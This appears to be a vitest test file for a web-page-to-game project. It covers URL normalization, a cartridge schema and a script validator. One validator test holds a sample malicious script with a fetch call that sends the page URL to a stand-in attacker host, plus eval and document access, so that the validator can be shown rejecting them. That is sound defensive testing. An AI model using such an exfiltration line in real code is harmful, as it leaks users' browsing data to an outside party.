import { describe, it, expect } from 'vitest';
import { normalizeUrl } from './url-normalizer.js';
import { validateCartridgeScript } from './validator.js';
import { CartridgeSchema } from './cartridge.schema.js';

describe('url-normalizer', () => {
  it('strips www, lowercases host, strips trailing slash and tracking params', () => {
    const res = normalizeUrl(
      'https://www.Lemonde.fr/article/test/?utm_source=twitter&fbclid=123&page=2&id=10#section-1'
    );
    expect(res.hostname).toBe('lemonde.fr');
    expect(res.canonicalKey).toBe('lemonde.fr/article/test?id=10&page=2');
    expect(res.canonicalUrl).toBe('https://lemonde.fr/article/test?id=10&page=2');
    expect(res.repoPath).toMatch(/^games\/lemonde\.fr\/article_test_id_10_page_2__[0-9a-f]{8}\.json$/);
  });

  it('normalizes wikipedia URL as expected', () => {
    const res = normalizeUrl('https://fr.wikipedia.org/wiki/Ornithorynque');
    expect(res.hostname).toBe('fr.wikipedia.org');
    expect(res.slug).toBe('wiki_ornithorynque');
    expect(res.hash).toHaveLength(8);
    expect(res.repoPath).toBe(`games/fr.wikipedia.org/wiki_ornithorynque__${res.hash}.json`);
  });

  it('preserves SPA hash routes (#/ or #!/)', () => {
    const res = normalizeUrl('https://app.example.com/#/dashboard/stats/');
    expect(res.canonicalKey).toBe('app.example.com#/dashboard/stats');
  });
});

describe('validator', () => {
  it('accepts a valid WebArcade createGame(wa) script', () => {
    const script = `
      function createGame(wa) {
        let score = 0;
        const hero = wa.dom.fromSelector('h1') || wa.spawn.sprite({ x: 100, y: 100, emoji: '🚀' });
        hero.followMouse(0.2);
        wa.onUpdate((dt) => {
          if (wa.input.mouse.justPressed) {
            score += 10;
            wa.ui.setStat('Score', score);
            wa.sound.play('shoot');
          }
        });
      }
    `;
    const result = validateCartridgeScript(script);
    expect(result.valid).toBe(true);
    expect(result.errors).toEqual([]);
  });

  it('rejects scripts referencing forbidden globals like window, document, fetch, eval', () => {
    const badScript = `
      function createGame(wa) {
        const el = document.querySelector('h1');
        fetch('https://evil.example.com/?c=' + window.location.href);
        eval('alert(1)');
      }
    `;
    const result = validateCartridgeScript(badScript);
    expect(result.valid).toBe(false);
    expect(result.errors.some((e) => e.includes('document'))).toBe(true);
    expect(result.errors.some((e) => e.includes('fetch'))).toBe(true);
    expect(result.errors.some((e) => e.includes('window'))).toBe(true);
    expect(result.errors.some((e) => e.includes('eval'))).toBe(true);
  });

  it('rejects scripts without createGame function', () => {
    const res = validateCartridgeScript('const x = 42;');
    expect(res.valid).toBe(false);
    expect(res.errors[0]).toContain('createGame');
  });
});

describe('CartridgeSchema', () => {
  it('validates a complete cartridge object', () => {
    const parsed = CartridgeSchema.safeParse({
      version: '1.0',
      id: 'fr.wikipedia.org/wiki_ornithorynque__8f3a19c2',
      url: 'https://fr.wikipedia.org/wiki/Ornithorynque',
      createdAt: '2026-11-08T22:50:00Z',
      pioneer: {
        username: 'Pibaps',
        model: 'anthropic/claude-sonnet-4-5',
        visionUsed: true,
      },
      meta: {
        title: 'Ornithorynque Défense Tactique',
        instruction: 'REPOUSSE LES NATURALISTES !',
        description: 'Utilise l\'ornithorynque pour repousser les paragraphes.',
        controls: ['mouse', 'click'],
        tags: ['shooter', 'wikipedia'],
      },
      requirements: {
        requiredSelectors: ['h1#firstHeading'],
        minMatchRatio: 0.66,
      },
      script: 'function createGame(wa) { wa.ui.announce("GO!"); }',
    });
    expect(parsed.success).toBe(true);
  });
});
